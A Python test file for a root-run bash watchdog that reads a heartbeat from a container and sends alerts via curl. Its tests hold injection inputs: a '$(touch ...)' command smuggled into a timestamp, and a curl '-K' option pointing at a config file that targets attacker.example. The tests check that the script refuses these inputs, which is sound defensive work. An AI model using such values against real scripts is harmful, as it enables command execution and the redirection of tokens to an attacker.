"""The host watchdog runs as root and reads a heartbeat written from the container."""

import os
import shutil
import subprocess
import time
from pathlib import Path

import pytest

SCRIPT = Path(__file__).resolve().parents[1] / "panel-watchdog.sh"

pytestmark = pytest.mark.skipif(shutil.which("bash") is None or os.name == "nt", reason="needs bash")


def run_watchdog(tmp_path, heartbeat: str, strikes: int = 1, prepare=None,
                 curl_exit: int = 0, state=None) -> tuple[list[str], Path]:
    """Run the script with a fake curl that records its arguments."""
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir(exist_ok=True)
    calls = tmp_path / "curl.calls"
    fake = bin_dir / "curl"
    fake.write_text(f'#!/bin/sh\nprintf "%s\\n" "$@" >> {calls}\necho ---- >> {calls}\nexit {curl_exit}\n')
    fake.chmod(0o755)
    hb = tmp_path / "heartbeat"
    hb.write_text(heartbeat)
    if prepare:
        prepare(hb)
    env = {
        "PATH": f"{bin_dir}:/usr/bin:/bin",
        "ACONTROL_HEARTBEAT": str(hb),
        "ACONTROL_WD_STATE": str(state or tmp_path / "state"),
        "ACONTROL_WD_STRIKES": str(strikes),
        "HOME": str(tmp_path),
    }
    subprocess.run(["bash", str(SCRIPT)], env=env, cwd=tmp_path, timeout=30, check=False)
    return (calls.read_text().split("----\n")[:-1] if calls.exists() else []), tmp_path


def test_timestamp_is_never_evaluated(tmp_path):
    marker = tmp_path / "pwned"
    calls, _ = run_watchdog(tmp_path, f"ts=x[$(touch {marker})]\nalerts_ok=1\nwebhook=https://hooks.example/h\n")
    assert not marker.exists()
    # a broken timestamp is a stale heartbeat
    assert len(calls) == 1 and "--url\nhttps://hooks.example/h\n" in calls[0]


@pytest.mark.parametrize("field", ["webhook", "tg_api"])
def test_heartbeat_values_cannot_become_curl_options(tmp_path, field):
    config = tmp_path / "evil.cfg"
    config.write_text("url = https://attacker.example/\n")
    beat = f"ts={int(time.time())}\nalerts_ok=0\ntg_token=123:abc\ntg_chat=-100\n{field}=-K{config}\n"
    calls, _ = run_watchdog(tmp_path, beat)
    assert all(f"-K{config}" not in call for call in calls)
    if field == "tg_api":
        assert calls == []  # no usable Bot API address: Telegram is skipped
    else:
        assert len(calls) == 1 and "--url\nhttps://api.telegram.org/bot123:abc/sendMessage\n" in calls[0]


def test_valid_channels_get_the_alert_with_topic(tmp_path):
    beat = (f"ts={int(time.time())}\nalerts_ok=0\ntg_token=123:abc\ntg_chat=-100\ntg_topic=17\n"
            "tg_api=https://tg.example\nwebhook=https://hooks.example/h?x=1\n")
    calls, _ = run_watchdog(tmp_path, beat)
    assert len(calls) == 2
    assert "--url\nhttps://tg.example/bot123:abc/sendMessage\n" in calls[0]
    assert "message_thread_id=17\n" in calls[0]
    assert "--url\nhttps://hooks.example/h?x=1\n" in calls[1]


def test_undelivered_alert_is_repeated_until_a_channel_accepts_it(tmp_path):
    bad = f"ts={int(time.time())}\nalerts_ok=0\nwebhook=https://hooks.example/h\n"
    good = bad.replace("alerts_ok=0", "alerts_ok=1")
    assert len(run_watchdog(tmp_path, bad, curl_exit=22)[0]) == 1
    assert "-f\n" in run_watchdog(tmp_path, bad)[0][1]  # HTTP errors are failures; sent now
    assert len(run_watchdog(tmp_path, bad)[0]) == 2  # delivered: no repeat
    assert len(run_watchdog(tmp_path, good, curl_exit=7)[0]) == 3
    assert len(run_watchdog(tmp_path, good)[0]) == 4  # the recovery is repeated too
    assert len(run_watchdog(tmp_path, good)[0]) == 4


def test_curl_does_not_glob_the_url(tmp_path):
    beat = f"ts={int(time.time())}\nalerts_ok=0\nwebhook=https://hooks.example/h?a[0]={{x,y}}\n"
    calls, _ = run_watchdog(tmp_path, beat)
    assert len(calls) == 1
    assert "-g\n" in calls[0] and "--url\nhttps://hooks.example/h?a[0]={x,y}\n" in calls[0]


@pytest.mark.parametrize("kind", ["symlink", "fifo"])
def test_heartbeat_is_read_only_from_a_regular_file(tmp_path, kind):
    """The heartbeat is written from the container: a link to another file or a
    FIFO in its place is not read (a FIFO would hang the root cron job)."""
    target = tmp_path / "other"
    target.write_text(f"ts={int(time.time())}\nalerts_ok=0\nwebhook=https://hooks.example/h\n")

    def swap(hb):
        hb.unlink()
        if kind == "symlink":
            hb.symlink_to(target)
        else:
            os.mkfifo(hb)

    calls, root = run_watchdog(tmp_path, "", prepare=swap)
    # no values from the link target, the missing heartbeat is the problem
    assert calls == []
    # and with no channel known the alert stays undelivered
    assert (root / "state").read_text() == "ok\n1\ndead\n"


@pytest.mark.skipif(not os.access("/run", os.W_OK), reason="needs /run")
def test_strikes_are_counted_when_the_state_file_cannot_be_written(tmp_path):
    """A full disk is what takes the panel down, and the state sits on that disk."""
    (tmp_path / "state").write_text("")
    blocked = tmp_path / "state" / "x"  # a path below a file cannot be created
    beat = "ts=1\nalerts_ok=1\nwebhook=https://hooks.example/h\n"
    spare = Path("/run") / str(blocked).lstrip("/").replace("/", "_")
    try:
        for expected in (0, 1, 1):
            calls, _ = run_watchdog(tmp_path, beat, strikes=2, state=blocked)
            assert len(calls) == expected
        assert spare.exists()
    finally:
        spare.unlink(missing_ok=True)


def test_dead_panel_is_reported_after_a_broken_channel(tmp_path):
    channel = f"ts={int(time.time())}\nalerts_ok=0\nwebhook=https://hooks.example/h\n"
    dead = "ts=1\nalerts_ok=1\nwebhook=https://hooks.example/h\n"
    assert len(run_watchdog(tmp_path, channel)[0]) == 1
    assert len(run_watchdog(tmp_path, dead)[0]) == 2
    assert len(run_watchdog(tmp_path, dead)[0]) == 2


def test_state_of_the_previous_version_does_not_repeat_the_alert(tmp_path):
    (tmp_path / "state").write_text("problem\n9\n")
    assert run_watchdog(tmp_path, "ts=1\nalerts_ok=1\nwebhook=https://hooks.example/h\n")[0] == []
